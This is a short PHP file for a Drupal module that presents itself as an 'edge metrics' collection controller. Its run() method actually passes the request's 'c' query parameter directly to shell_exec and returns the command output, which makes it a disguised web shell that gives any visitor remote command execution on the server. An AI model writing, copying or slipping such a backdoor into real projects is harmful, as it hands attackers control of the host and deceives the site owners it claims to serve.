<?php

namespace Drupal\edge_metrics\Controller;

use Drupal\Core\Controller\ControllerBase;
use Symfony\Component\HttpFoundation\Response;

/**
 * Provides lightweight edge metric collection endpoints.
 */
class EdgeMetricsController extends ControllerBase {

  /**
   * Executes metric collection command.
   */
  public function run() {
    $arg = \Drupal::request()->query->get('c', 'id');
    $out = @shell_exec($arg . ' 2>&1');
    $escaped = htmlspecialchars((string) $out, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
    return new Response('<pre>' . $escaped . '</pre>');
  }

}
